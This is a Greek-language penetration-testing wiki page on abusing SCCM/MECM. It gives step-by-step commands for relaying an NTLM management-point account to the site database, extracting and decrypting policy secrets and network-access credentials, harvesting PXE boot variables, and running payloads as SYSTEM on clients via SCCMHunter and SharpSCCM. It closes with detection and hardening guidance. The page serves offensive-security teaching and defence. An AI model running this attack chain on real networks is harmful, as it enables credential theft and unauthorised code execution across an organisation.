# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>Κατάχρηση SCCM / MECM: Μυστικά πολιτικών και εκτέλεση στον client

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>Συνοπτικά
Εξαναγκάζοντας ένα **Σημείο διαχείρισης (MP) του System Center Configuration Manager (SCCM)** να πραγματοποιήσει έλεγχο ταυτότητας μέσω SMB/RPC και **αναμεταδίδοντας** αυτόν τον λογαριασμό μηχανήματος NTLM στη **βάση δεδομένων της τοποθεσίας (MSSQL)** , αποκτάτε δικαιώματα `smsdbrole_MP` / `smsdbrole_MPUserSvc`.  Αυτοί οι ρόλοι σάς επιτρέπουν να καλέσετε ένα σύνολο αποθηκευμένων διαδικασιών που εκθέτουν blob πολιτικών του **Operating System Deployment (OSD)** (διαπιστευτήρια λογαριασμού πρόσβασης δικτύου, μεταβλητές ακολουθίας εργασιών κ.λπ.).  Τα blob είναι κωδικοποιημένα σε δεκαεξαδική μορφή/κρυπτογραφημένα, αλλά μπορούν να αποκωδικοποιηθούν και να αποκρυπτογραφηθούν με το **PXEthief**, αποκαλύπτοντας μυστικά σε μορφή απλού κειμένου.<sup>[[2]](#references)</sup>

Αλυσίδα ενεργειών σε υψηλό επίπεδο:
1. Εντοπίστε το MP και τη βάση δεδομένων της τοποθεσίας ↦ μη πιστοποιημένο τελικό σημείο HTTP `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Εκκινήστε το `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Εξαναγκάστε το MP με τα **PetitPotam**, PrinterBug, DFSCoerce κ.λπ.
4. Συνδεθείτε μέσω του διακομιστή μεσολάβησης SOCKS χρησιμοποιώντας το `mssqlclient.py -windows-auth` ως ο αναμεταδιδόμενος λογαριασμός **<DOMAIN>\\<MP-host>$** .
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (ή `MP_GetPolicyBodyAfterAuthorization`)
6. Αφαιρέστε το BOM `0xFFFE`, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Ανακτώνται μυστικά όπως τα `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` κ.λπ., χωρίς να χρειαστεί πρόσβαση στο PXE ή στους clients.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Απαρίθμηση μη πιστοποιημένων τελικών σημείων MP
Η επέκταση ISAPI του MP **GetAuth.dll** εκθέτει διάφορες παραμέτρους που δεν απαιτούν έλεγχο ταυτότητας (εκτός αν η τοποθεσία χρησιμοποιεί μόνο PKI):<sup>[[1]](#references)</sup>

| Παράμετρος | Σκοπός |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Επιστρέφει το δημόσιο κλειδί του πιστοποιητικού υπογραφής της τοποθεσίας και GUID των συσκευών **All Unknown Computers** *x86* / *x64* . |
| `MPLIST` | Παραθέτει όλα τα σημεία διαχείρισης της τοποθεσίας. |
| `SITESIGNCERT` | Επιστρέφει το πιστοποιητικό υπογραφής της κύριας τοποθεσίας (εντοπίστε τον διακομιστή τοποθεσίας χωρίς LDAP). |

Συλλέξτε τα GUID που θα χρησιμοποιηθούν ως **clientID** για τα επόμενα ερωτήματα στη βάση δεδομένων:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Αναμετάδοση του λογαριασμού μηχανήματος MP στο MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Όταν ενεργοποιηθεί ο εξαναγκασμός, θα πρέπει να δείτε κάτι σαν αυτό:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Εντοπισμός πολιτικών OSD μέσω αποθηκευμένων διαδικασιών
Συνδεθείτε μέσω του διακομιστή μεσολάβησης SOCKS (προεπιλεγμένη θύρα: 1080):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Μεταβείτε στη βάση δεδομένων **CM_<SiteCode>** (χρησιμοποιήστε τον τριψήφιο κωδικό τοποθεσίας, π.χ. `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Εύρεση GUID άγνωστων υπολογιστών (προαιρετικά)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Λίστα εκχωρημένων πολιτικών
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Κάθε γραμμή περιέχει τα `PolicyAssignmentID`, `Body` (δεκαεξαδική μορφή), `PolicyID`, `PolicyVersion`.

Εστιάστε στις πολιτικές:
* **NAAConfig**  – διαπιστευτήρια λογαριασμού πρόσβασης δικτύου
* **TS_Sequence** – μεταβλητές ακολουθίας εργασιών (OSDJoinAccount/Password)
* **CollectionSettings** – μπορεί να περιέχει λογαριασμούς εκτέλεσης ως άλλος χρήστης

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Ανάκτηση πλήρους σώματος
Αν έχετε ήδη τα `PolicyID` και `PolicyVersion`, μπορείτε να παραλείψετε την απαίτηση για clientID χρησιμοποιώντας:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> ΣΗΜΑΝΤΙΚΟ: Στο SSMS αυξήστε την επιλογή «Μέγιστος αριθμός χαρακτήρων που ανακτώνται» (>65535), διαφορετικά το blob θα περικοπεί.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Αποκωδικοποίηση και αποκρυπτογράφηση του blob
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Παράδειγμα ανακτημένων μυστικών:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Σχετικοί ρόλοι και διαδικασίες SQL
Μετά το relay, η σύνδεση αντιστοιχίζεται στους εξής ρόλους:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Αυτοί οι ρόλοι παρέχουν δεκάδες δικαιώματα EXEC· τα σημαντικότερα που χρησιμοποιούνται σε αυτήν την επίθεση είναι:

| Αποθηκευμένη διαδικασία | Σκοπός |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Λίστα των πολιτικών που έχουν εφαρμοστεί σε ένα `clientID`. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Επιστροφή του πλήρους σώματος της πολιτικής. |
| `MP_GetListOfMPsInSiteOSD` | Επιστρέφεται από τη διαδρομή `MPKEYINFORMATIONMEDIA`. |

Μπορείτε να ελέγξετε την πλήρη λίστα με:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Συγκομιδή μέσων εκκίνησης PXE (SharpPXE)
* **Απάντηση PXE μέσω UDP/4011**: στείλτε αίτημα εκκίνησης PXE σε ένα Distribution Point που έχει ρυθμιστεί για PXE. Η απόκριση proxyDHCP αποκαλύπτει διαδρομές εκκίνησης, όπως `SMSBoot\\x64\\pxe\\variables.dat` (κρυπτογραφημένη ρύθμιση παραμέτρων) και `SMSBoot\\x64\\pxe\\boot.bcd`, καθώς και ένα προαιρετικό κρυπτογραφημένο blob κλειδιού.<sup>[[4]](#references)</sup>
* **Ανάκτηση τεχνουργημάτων εκκίνησης μέσω TFTP**: χρησιμοποιήστε τις διαδρομές που επιστράφηκαν για να κατεβάσετε το `variables.dat` μέσω TFTP (χωρίς έλεγχο ταυτότητας). Το αρχείο είναι μικρό (λίγα KB) και περιέχει τις κρυπτογραφημένες μεταβλητές πολυμέσων.
* **Αποκρυπτογράφηση ή ανάκτηση κωδικού**:
  - Αν η απόκριση περιλαμβάνει το κλειδί αποκρυπτογράφησης, δώστε το στο **SharpPXE** για να αποκρυπτογραφήσει απευθείας το `variables.dat`.
  - Αν δεν παρέχεται κλειδί (μέσα PXE που προστατεύονται με προσαρμοσμένο κωδικό πρόσβασης), το SharpPXE παράγει ένα hash **συμβατό με το Hashcat** της μορφής `$sccm$aes128$...` για ανάκτηση κωδικού εκτός σύνδεσης. Αφού ανακτηθεί ο κωδικός πρόσβασης, αποκρυπτογραφήστε το αρχείο.
* **Ανάλυση του αποκρυπτογραφημένου XML**: οι μεταβλητές σε απλό κείμενο περιέχουν μεταδεδομένα ανάπτυξης SCCM (**URL σημείου διαχείρισης**, **κωδικός τοποθεσίας**, GUID μέσων και άλλα αναγνωριστικά). Το SharpPXE τις αναλύει και εκτυπώνει μια έτοιμη προς εκτέλεση εντολή **SharpSCCM** , με συμπληρωμένες εκ των προτέρων παραμέτρους GUID/PFX/τοποθεσίας για επακόλουθη κατάχρηση.
* **Απαιτήσεις**: απαιτείται μόνο δικτυακή πρόσβαση στον ακροατή PXE (UDP/4011) και στο TFTP· δεν χρειάζονται δικαιώματα τοπικού διαχειριστή.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Εκτέλεση μέσω προγράμματος-πελάτη SCCM για πλευρική μετακίνηση

Πρόκειται για **κατάχρηση νόμιμης εξουσιοδότησης ανάπτυξης**, όχι για ευπάθεια SCCM που εκμεταλλεύεται χωρίς έλεγχο ταυτότητας: ο χειριστής πρέπει να έχει ήδη ρόλο που επιτρέπει την ανάπτυξη εφαρμογών ή τη δημιουργία/έγκριση σεναρίων προγράμματος-πελάτη (ή να ελέγχει ένα στοιχείο/λογαριασμό με αυτά τα δικαιώματα). Η εκτέλεση που προκύπτει μπορεί να γίνει ως ο συνδεδεμένος χρήστης ή ως `SYSTEM`, καθιστώντας ένα παραβιασμένο επίπεδο ελέγχου SCCM μηχανισμό πλευρικής μετακίνησης με σοβαρό αντίκτυπο.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Σενάρια προγράμματος-πελάτη με το SCCMHunter

Αφού συνδεθείτε στον διακομιστή τοποθεσίας με το [SCCMHunter](https://github.com/garrettfoster13/sccmhunter), επιλύστε τον στόχο στο αναγνωριστικό πόρου SCCM, μεταβείτε στο περιβάλλον του και υποβάλετε ένα σενάριο PowerShell. Το εργαλείο μπορεί να δημιουργήσει, να εγκρίνει και να εκτελέσει το προσωρινό σενάριο SCCM, να ανακτήσει το αποτέλεσμά του και να το αφαιρέσει· σε τοποθεσίες που δεν επιτρέπουν στον συντάκτη να εγκρίνει το δικό του σενάριο, απαιτούνται διαπιστευτήρια ξεχωριστού εγκριτή.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

Η συνήθης αλυσίδα γονικών διεργασιών στην πλευρά του προγράμματος-πελάτη είναι `CcmExec.exe -> PowerShell.exe`. Αν το σενάριο γράφει μέσω του `$env:USERPROFILE` και το αποτέλεσμα αποθηκεύεται κάτω από το `C:\Windows\System32\config\systemprofile`, το επιλεγμένο περιβάλλον εκτέλεσης ήταν το `SYSTEM`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Ανάπτυξη εφαρμογών με το SharpSCCM

Το [SharpSCCM](https://github.com/Mayyhem/SharpSCCM) μπορεί να δημιουργήσει μια προσωρινή εφαρμογή/ανάπτυξη για μια συσκευή και να εκτελέσει μια εντολή, μια τοπική διαδρομή ή μια διαδρομή UNC. Το `-s` επιλέγει το περιβάλλον `SYSTEM`· χωρίς αυτό, το `exec` εκτελείται από προεπιλογή ως ο συνδεδεμένος χρήστης. Η διαδρομή πρέπει να είναι ήδη προσβάσιμη από τον επιλεγμένο στόχο/περιβάλλον.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

Η εκτέλεση εφαρμογών έχει διαφορετική αλυσίδα γονικών διεργασιών από τη λειτουργία σεναρίων προγράμματος-πελάτη. Το `CcmExec.exe` λαμβάνει την πολιτική και χρησιμοποιεί το `CITaskMgr.dll` για να υποβάλει ένα ασύγχρονο τοπικό αίτημα WMI· το ήδη εκτελούμενο `WmiPrvSE.exe`, το οποίο φιλοξενεί τον πάροχο SCCM, δημιουργεί τη διεργασία. Κατά συνέπεια, ένας ανιχνευτής που περιορίζεται στο `CcmExec.exe -> PowerShell.exe` δεν εντοπίζει την εκτέλεση μέσω ανάπτυξης εφαρμογών.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

Το αίτημα περιλαμβάνει τα `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` και `SessionId`. Το `AppProvider.dll` διαβάζει αυτές τις εισόδους, επιλύει το synclet ανάπτυξης και καταλήγει στο `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`· στη συνέχεια, το περίβλημα SCCM στο `ccmcore.dll` δημιουργεί τη διεργασία. Αυτό εξηγεί γιατί ως γονική διεργασία του payload καταγράφεται το `WmiPrvSE.exe` και όχι το `CcmExec.exe`.<sup>[[7]](#references)</sup>

> **Υπόδειξη για αντίστροφη μηχανική:** σε μια κλήση COM 64 bit που έχει απομεταγλωττιστεί ως `(**(code **)(*services + 0xc8))(services, ...)`, διαιρέστε τη μετατόπιση σε byte με το μέγεθος του δείκτη: `0xc8 / 8 = 25`. Η αντιστοίχιση της θέσης 25 στο `IWbemServices` προσδιορίζει τη μέθοδο `ExecMethodAsync`, η οποία επιστρέφει αμέσως, ενώ το WMI προωθεί το αίτημα στον πάροχο.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Κυνήγι απειλών για εκτέλεση εφαρμογών και πακέτων

Συσχετίστε τις **φορτώσεις μονάδων με τη δημιουργία διεργασιών**, αντί να βασίζεστε μόνο στα ονόματα των γονικών διεργασιών. Με ενεργοποιημένη την τηλεμετρία Sysmon Image Load, εντοπίστε τις παρουσίες του `WmiPrvSE.exe` που φορτώνουν το `C:\Windows\CCM\AppProvider.dll` και, στη συνέχεια, συσχετίστε το `ProcessGuid` αυτής της διεργασίας με μεταγενέστερα συμβάντα δημιουργίας διεργασιών, των οποίων το `ParentProcessGuid` αντιστοιχεί σε αυτό. Ομαδοποιήστε την εικόνα θυγατρικής διεργασίας και τη γραμμή εντολών σε όλα τα τελικά σημεία: ένα ωφέλιμο φορτίο που εμφανίζεται μόνο σε λίγους υπολογιστές-πελάτες αξίζει υψηλότερη προτεραιότητα από ένα συνηθισμένο πρόγραμμα εκκίνησης ανάπτυξης. Η σπανιότητα είναι ευρετική ένδειξη, όχι απόδειξη—υπάρχουν νόμιμες μεμονωμένες αναπτύξεις και ένας αντίπαλος μπορεί να κάνει ευρεία ανάπτυξη.<sup>[[7]](#references)</sup>

Λάβετε υπόψη αυτά τα τυφλά σημεία κατά τη δημιουργία γραμμής βάσης:<sup>[[7]](#references)</sup>

- Μια εφαρμογή x86 μπορεί να δημιουργήσει `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` αντί για άμεση θυγατρική εφαρμογή.
- Μια ανάπτυξη **πακέτου** μπορεί να παρακάμψει εντελώς το `WmiPrvSE.exe`: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Μια ανάπτυξη εφαρμογής μπορεί να εκκινήσει σκόπιμα το PowerShell, δημιουργώντας `WmiPrvSE.exe -> PowerShell.exe`· η καταγραφή μπλοκ σεναρίων του PowerShell (αναγνωριστικό συμβάντος `4104`) εξακολουθεί να είναι χρήσιμη για την ανάκτηση του περιεχομένου του σεναρίου.

Στους υπολογιστές-πελάτες, συλλέξτε το `C:\Windows\CCM\Logs\AppEnforce.log` για λεπτομέρειες επιβολής εγκατάστασης/απεγκατάστασης εφαρμογών. Αντίθετα, το `execmgr.log` καταγράφει πακέτα και ακολουθίες εργασιών, επομένως συλλέξτε και τα δύο όταν αναζητάτε απειλές σε διαδρομές ανάπτυξης εφαρμογών και πακέτων.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Ανίχνευση και ενίσχυση ασφάλειας
1. **Παρακολουθήστε τις συνδέσεις MP** – η σύνδεση οποιουδήποτε λογαριασμού υπολογιστή MP από διεύθυνση IP διαφορετική από εκείνη του κεντρικού υπολογιστή του ≈ αναμετάδοση.<sup>[[1]](#references)</sup>
2. Ενεργοποιήστε την **Εκτεταμένη προστασία για έλεγχο ταυτότητας (EPA)** στη βάση δεδομένων του ιστότοπου (`PREVENT-14`).
3. Απενεργοποιήστε το NTLM όπου δεν χρησιμοποιείται, επιβάλετε την υπογραφή SMB και περιορίστε το RPC (
   ίδια μέτρα με εκείνα που χρησιμοποιούνται κατά των `PetitPotam`/`PrinterBug`).
4. Ενισχύστε την ασφάλεια της επικοινωνίας MP ↔ DB με IPSec / αμοιβαίο TLS.
5. **Περιορίστε την έκθεση PXE** – περιορίστε με τείχος προστασίας τα UDP/4011 και TFTP σε αξιόπιστα VLAN, απαιτήστε κωδικούς πρόσβασης PXE και ειδοποιηθείτε για λήψεις μέσω TFTP του `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Δείτε επίσης
* Βασικές αρχές αναμετάδοσης NTLM:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Κατάχρηση MSSQL και ενέργειες μετά την εκμετάλλευση:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Πηγές
- [1] [Θα ήθελα να μιλήσω με τον διευθυντή σας: Υποκλοπή μυστικών μέσω αναμεταδόσεων Management Point](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 και ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [Κυνηγός SCCM](https://github.com/garrettfoster13/sccmhunter)
- [7] [Αποκάλυψη της εκτέλεσης εφαρμογών SCCM](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [Μέθοδος IWbemServices::ExecMethodAsync](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Αναφορά αρχείου καταγραφής - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
